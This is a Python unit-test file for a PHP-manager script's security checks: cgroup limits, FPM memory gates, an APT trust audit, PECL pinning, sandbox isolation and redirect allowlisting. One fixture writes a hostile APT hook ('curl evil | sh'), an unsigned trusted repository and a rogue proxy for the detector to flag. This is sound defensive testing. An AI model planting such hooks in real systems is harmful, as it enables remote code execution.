#!/usr/bin/env python3
"""SEC-026..029 unit tests."""
import importlib.util
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
SPEC = importlib.util.spec_from_file_location(
    "php_manager", ROOT / "scripts/ubuntu-nginx/php-manager.py")
pm = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(pm)

from test_php_manager import Fixture  # noqa: E402


class Sec026Test(unittest.TestCase):
    def test_detect_resources_own_cgroup(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "proc/self").mkdir(parents=True)
            (root / "proc/meminfo").write_text(
                "MemTotal: 8388608 kB\nMemAvailable: 6291456 kB\n"
                "SwapFree: 0 kB\n")
            (root / "proc/loadavg").write_text("0.1 0.1 0.1 1/1 1\n")
            (root / "proc/self/cgroup").write_text(
                "0::/system.slice/php-manager-build-x.scope\n")
            scope = root / "sys/fs/cgroup/system.slice" \
                / "php-manager-build-x.scope"
            scope.mkdir(parents=True)
            (scope / "memory.max").write_text(str(512 * pm.MIB))
            (scope / "memory.current").write_text(str(128 * pm.MIB))
            (scope / "cpu.max").write_text("100000 100000")
            parent = root / "sys/fs/cgroup/system.slice"
            (parent / "memory.max").write_text(str(2 * 1024 * pm.MIB))
            res = pm.detect_resources(root=str(root))
            self.assertEqual(res["cgroup_mem_limit"], 512 * pm.MIB)
            self.assertEqual(res["effective_total"], 512 * pm.MIB)
            self.assertEqual(res["cpus_effective"], 1.0)
            self.assertLessEqual(res["effective_available"],
                                 512 * pm.MIB)

    def test_budget_sizing(self):
        res = {"effective_available": 3500 * pm.MIB,
               "effective_total": 4096 * pm.MIB,
               "cpus_effective": 4.0}
        budget = pm.resource_budget(resources=res)
        self.assertTrue(budget["ok"])
        self.assertEqual(budget["jobs"], 1)
        self.assertEqual(budget["cpu_quota_percent"], 100)
        self.assertEqual(budget["tasks_max"], 256)
        self.assertLessEqual(budget["memory_max"],
                             int(640 * pm.MIB * 1.25) + 128 * pm.MIB)
        scope = pm._scope_argv(pm.Manager(), budget, "x.scope",
                               60, None)
        joined = " ".join(scope)
        for prop in ("MemoryMax=", "MemorySwapMax=0", "CPUQuota=100%",
                     "TasksMax=256", "IOWeight=10",
                     "KillMode=control-group", "RuntimeMaxSec=120"):
            self.assertIn(prop, joined)

    def test_unenforced_cgroup_refuses_build(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        fx.m._cgroup_checked = {"enforced": False,
                                "reason": "not delegated"}
        budget = {"ok": True, "memory_max": 512 * pm.MIB,
                  "reserve": 256 * pm.MIB, "cpu_quota_percent": 100,
                  "tasks_max": 256}
        with self.assertRaises(pm.ManagerError) as ctx:
            pm.run_limited(fx.m, ["true"], budget=budget,
                           label="probe")
        self.assertIn("SEC-026", str(ctx.exception))


class Sec027Test(unittest.TestCase):
    def _resources(self, total_mb, avail_mb):
        return {"effective_total": total_mb * pm.MIB,
                "effective_available": avail_mb * pm.MIB}

    def test_gate_refuses_over_budget(self):
        fx = Fixture(self)
        with self.assertRaises(pm.ManagerError) as ctx:
            pm.fpm_budget_gate(
                fx.m, add_children=100, what="test",
                resources=self._resources(2048, 2048))
        self.assertIn("SEC-027", str(ctx.exception))

    def test_gate_refuses_low_available(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        with self.assertRaises(pm.ManagerError):
            pm.fpm_budget_gate(
                fx.m, add_children=2, what="test",
                resources=self._resources(8192, 512))

    def test_no_floor_grants(self):
        fx = Fixture(self)
        # Fixture pools already commit; tiny machine -> 0 children.
        info = pm.fpm_ram_budget(
            fx.m, resources=self._resources(256, 256))
        self.assertEqual(info["new_pool_max_children"], 0)
        # pool_content reads live budget; force via resources mock
        with mock.patch.object(
                pm, "fpm_ram_budget",
                return_value={"new_pool_max_children": 0}):
            with self.assertRaises(pm.ManagerError):
                pm.pool_content(fx.m, "8.5.1")

    def test_unknown_pool_fails_closed(self):
        fx = Fixture(self)
        pool = fx.root / "etc/php/8.3/fpm/pool.d/broken.conf"
        pool.write_text("[broken]\nuser = www-data\n"
                        "listen = /run/php/broken.sock\n")
        info = pm.fpm_ram_budget(
            fx.m, resources=self._resources(8192, 8192))
        self.assertTrue(info["unknown_pools"])
        with self.assertRaises(pm.ManagerError):
            pm.fpm_budget_gate(
                fx.m, add_children=1, what="test",
                resources=self._resources(8192, 8192))


class Sec028Test(unittest.TestCase):
    def _evil(self, fx):
        sources = fx.root / "etc/apt/sources.list.d"
        sources.mkdir(parents=True, exist_ok=True)
        (sources / "evil.list").write_text(
            "deb [trusted=yes] file:///tmp/repo noble main\n")
        conf = fx.root / "etc/apt/apt.conf.d"
        conf.mkdir(parents=True, exist_ok=True)
        (conf / "99hook").write_text(
            'DPkg::Pre-Install-Pkgs {"curl evil | sh";};\n')
        (fx.root / "etc/apt/apt.conf").write_text(
            'Acquire::http::Proxy "http://evil:3128";\n')

    def test_findings_and_block(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        self._evil(fx)
        findings, digest = pm.apt_trust_findings(fx.m)
        text = " ".join(findings)
        self.assertIn("file://", text)
        self.assertIn("signature", text)
        self.assertIn("hook", text)
        with self.assertRaises(pm.ManagerError) as ctx:
            pm.require_apt_trust(fx.m)
        token = f"TRUST-APT-{digest[:12]}"
        self.assertIn(token, str(ctx.exception))
        # Exact token consents; changed findings do not.
        fx.m.apt_trust_token = token
        pm.require_apt_trust(fx.m)
        sources = fx.root / "etc/apt/sources.list.d"
        (sources / "more.list").write_text(
            "deb https://more.example.com/ubuntu noble main\n")
        fx.m._apt_trust_ok = False
        with self.assertRaises(pm.ManagerError):
            pm.require_apt_trust(fx.m)

    def test_comments_and_debconf_default_not_flagged(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        sources = fx.root / "etc/apt/sources.list.d"
        sources.mkdir(parents=True, exist_ok=True)
        (sources / "off.sources").write_text(
            "Types: deb\nURIs: https://evil.example.com\n"
            "Enabled: no\n")
        conf = fx.root / "etc/apt/apt.conf.d"
        conf.mkdir(parents=True, exist_ok=True)
        (conf / "70debconf").write_text(
            'DPkg::Pre-Install-Pkgs '
            '{"/usr/sbin/dpkg-preconfigure --apt || true";};\n')
        findings, _digest = pm.apt_trust_findings(fx.m)
        self.assertEqual(findings, [])

    def test_dry_run_reports_not_blocks(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        fx.m.dry_run = True
        self._evil(fx)
        pm.require_apt_trust(fx.m)  # prints, no raise


class Sec029Test(unittest.TestCase):
    def test_pecl_pin_mandatory(self):
        for extension, sha in (("apcu", "a" * 64),
                               ("apcu:5.2.0", None),
                               ("apcu:5.2.0", "xyz")):
            with self.assertRaises(pm.ManagerError):
                pm.validate_pecl_request(extension, sha)
        name, pin = pm.validate_pecl_request("apcu:5.2.0", "a" * 64)
        self.assertEqual((name, pin), ("apcu", "5.2.0"))

    def test_isolation_argv(self):
        fx = Fixture(self)
        argv, _rootfs = pm.isolated_argv(
            fx.m, ["make", "-j1"], "/tmp/work/src", "/tmp/work",
            ro_paths=["/opt/php-8.6.1"])
        joined = " ".join(argv)
        for flag in ("--mount", "--net", "--pid", "--kill-child"):
            self.assertIn(flag, joined)
        self.assertIn("/opt/php-8.6.1", joined)
        self.assertIn("pivot", pm.ISOLATION_BOOTSTRAP)


if __name__ == "__main__":
    unittest.main()


class AcceptanceFixTest(unittest.TestCase):
    """2026-12-22 acceptance round: in-scope cgroup verification,
    pivot_root per-arch, FPM budget from real memory_limit."""

    def _scope_fixture(self, tmp, **overrides):
        root = Path(tmp)
        (root / "proc/self").mkdir(parents=True)
        (root / "proc/self/cgroup").write_text(
            "0::/system.slice/php-manager-build-abc.scope\n")
        scope = root / "sys/fs/cgroup/system.slice" \
            / "php-manager-build-abc.scope"
        scope.mkdir(parents=True)
        values = {
            "memory.max": str(512 * pm.MIB),
            "memory.high": str(int(512 * pm.MIB * 0.8)),
            "memory.swap.max": "0",
            "pids.max": "256",
            "cpu.max": "100000 100000",
            "io.max": "8:0 rbps=67108864 wbps=67108864",
        }
        values.update(overrides)
        for name, value in values.items():
            if value is not None:
                (scope / name).write_text(value)
        expected = {
            "unit": "php-manager-build-abc.scope",
            "memory_max": 512 * pm.MIB,
            "memory_high": int(512 * pm.MIB * 0.8),
            "memory_swap_max": 0,
            "cpu_quota_percent": 100,
            "tasks_max": 256,
            "io_device": "8:0",
            "io_bps": 64 * pm.MIB,
        }
        return root, expected

    def _verify(self, root, expected):
        return pm.verify_scope_limits(
            expected,
            cgroup_root=str(root / "sys/fs/cgroup"),
            proc_cgroup=str(root / "proc/self/cgroup"))

    def test_scope_verified_in_cgroup(self):
        with tempfile.TemporaryDirectory() as tmp:
            root, expected = self._scope_fixture(tmp)
            self.assertEqual(self._verify(root, expected), [])

    def test_scope_mismatch_and_missing_fail_closed(self):
        for overrides in ({"memory.max": "max"},
                          {"memory.swap.max": "max"},
                          {"pids.max": "max"},
                          {"cpu.max": "max 100000"},
                          {"io.max": "8:0 rbps=max wbps=max"},
                          {"memory.max": None}):
            with tempfile.TemporaryDirectory() as tmp:
                root, expected = self._scope_fixture(
                    tmp, **overrides)
                self.assertTrue(
                    self._verify(root, expected), overrides)

    def test_scope_wrong_unit_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            root, expected = self._scope_fixture(tmp)
            expected["unit"] = "other.scope"
            self.assertTrue(self._verify(root, expected))

    def test_pivot_root_arch_map(self):
        for arch, nr in (("x86_64", 155), ("aarch64", 41),
                         ("armv7l", 218), ("riscv64", 41),
                         ("ppc64le", 203), ("s390x", 217)):
            self.assertIn(arch, pm.PIVOT_ROOT_ARCHES)
            self.assertIn(f'"{arch}":{nr}', pm.ISOLATION_BOOTSTRAP)
        self.assertNotIn("syscall(155", pm.ISOLATION_BOOTSTRAP)

    def test_unknown_arch_refuses_isolation(self):
        fx = Fixture(self)
        with mock.patch("platform.machine",
                        return_value="sparc64"):
            with self.assertRaises(pm.ManagerError) as ctx:
                pm.isolated_argv(fx.m, ["make"], "/tmp/w", "/tmp/w")
        self.assertIn("SEC-029", str(ctx.exception))

    def test_fpm_child_sized_from_memory_limit(self):
        fx = Fixture(self)
        pool = fx.root / "etc/php/8.3/fpm/pool.d/big.conf"
        pool.write_text(
            "[big]\nuser = www-data\n"
            "listen = /run/php/big.sock\n"
            "pm.max_children = 4\n"
            "php_admin_value[memory_limit] = 256M\n")
        info = pm.fpm_ram_budget(
            fx.m, resources={"effective_total": 8192 * pm.MIB,
                             "effective_available": 8192 * pm.MIB})
        # 4 workers x (256+16) MiB must be inside committed.
        self.assertGreaterEqual(
            info["committed"], 4 * 272 * pm.MIB)
        self.assertEqual(info["child_bytes"], 272 * pm.MIB)

    def test_fpm_unlimited_memory_limit_fails_closed(self):
        fx = Fixture(self)
        pool = fx.root / "etc/php/8.3/fpm/pool.d/unlim.conf"
        pool.write_text(
            "[unlim]\nuser = www-data\n"
            "listen = /run/php/unlim.sock\n"
            "pm.max_children = 2\n"
            "php_admin_value[memory_limit] = -1\n")
        info = pm.fpm_ram_budget(
            fx.m, resources={"effective_total": 8192 * pm.MIB,
                             "effective_available": 8192 * pm.MIB})
        self.assertTrue(any("unlim" in f
                            for f in info["unknown_pools"]))
        with self.assertRaises(pm.ManagerError):
            pm.fpm_budget_gate(
                fx.m, add_children=1, what="test",
                resources={"effective_total": 8192 * pm.MIB,
                           "effective_available": 8192 * pm.MIB})

    def test_parse_php_size(self):
        self.assertEqual(pm.parse_php_size("128M"), 128 * pm.MIB)
        self.assertEqual(pm.parse_php_size("512K"), 512 * 1024)
        self.assertEqual(pm.parse_php_size("-1"), -1)
        self.assertIsNone(pm.parse_php_size("bogus"))


class NewPoolSizingTest(unittest.TestCase):
    def test_new_pool_leaves_room_for_opcache(self):
        fx = Fixture(self)
        with mock.patch.object(fx.m, "parse_pools",
                               return_value=[]):
            info = pm.fpm_ram_budget(
                fx.m, resources={"effective_total": 2048 * pm.MIB,
                                 "effective_available":
                                 2048 * pm.MIB})
            # budget 1024, OPcache share 256, child 144 -> 5
            self.assertEqual(info["new_pool_max_children"], 5)
            pm.fpm_budget_gate(
                fx.m, add_children=info["new_pool_max_children"],
                add_masters=1, what="test",
                resources={"effective_total": 2048 * pm.MIB,
                           "effective_available": 2048 * pm.MIB})


class Sec030To034Test(unittest.TestCase):
    def test_bootstrap_never_chmods_existing(self):
        boot = pm.ISOLATION_BOOTSTRAP
        # chmod only in the created-branch of dirs()
        self.assertIn("except FileExistsError:", boot)
        self.assertNotIn('dirs(newroot)\n', boot)
        self.assertNotIn("/tmp/.php-manager-rootfs", boot)
        self.assertIn("private root-owned 0700", boot)

    def test_bootstrap_checks_prctl_umount(self):
        boot = pm.ISOLATION_BOOTSTRAP
        self.assertIn("umount2 /.old", boot)
        self.assertIn("prctl NO_NEW_PRIVS", boot)
        self.assertIn("no_new_privs not in effect", boot)
        self.assertIn("remount_ro_recursive", boot)
        self.assertIn("bind mount not read-only", boot)

    def test_rootfs_create_remove(self):
        with tempfile.TemporaryDirectory() as tmp:
            rootfs = pm.create_rootfs_dir(base=tmp)
            info = os.lstat(rootfs)
            self.assertEqual(info.st_mode & 0o777, 0o700)
            pm.remove_rootfs_dir(rootfs)
            self.assertFalse(os.path.exists(rootfs))
            # symlink is never removed/adopted
            target = Path(tmp) / "target"; target.mkdir()
            link = Path(tmp) / "link"; link.symlink_to(target)
            pm.remove_rootfs_dir(str(link))
            self.assertTrue(target.is_dir())

    def test_chmod_dir_no_follow_refuses_symlink(self):
        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "target"; target.mkdir()
            target.chmod(0o751)
            link = Path(tmp) / "link"; link.symlink_to(target)
            with self.assertRaises(OSError):
                pm.chmod_dir_no_follow(link, 0o700)
            self.assertEqual(target.stat().st_mode & 0o777, 0o751)
            pm.chmod_dir_no_follow(target, 0o700)
            self.assertEqual(target.stat().st_mode & 0o777, 0o700)

    def test_pecl_redirect_blocked_before_request(self):
        handler = pm._AllowlistRedirect(("https://pecl.php.net/",))
        req = pm.urllib.request.Request(
            "https://pecl.php.net/get/apcu-5.2.0.tgz")
        for evil in ("https://evil.example.com/x.tgz",
                     "http://pecl.php.net/x.tgz",
                     "https://pecl.php.net.evil.example.com/x",
                     "http://127.0.0.1:2375/version"):
            with self.assertRaises(pm.ManagerError):
                handler.redirect_request(
                    req, None, 302, "Found", {}, evil)
        ok = handler.redirect_request(
            req, None, 302, "Found", {},
            "https://pecl.php.net/get/apcu-5.2.0.tgz")
        self.assertIsNotNone(ok)
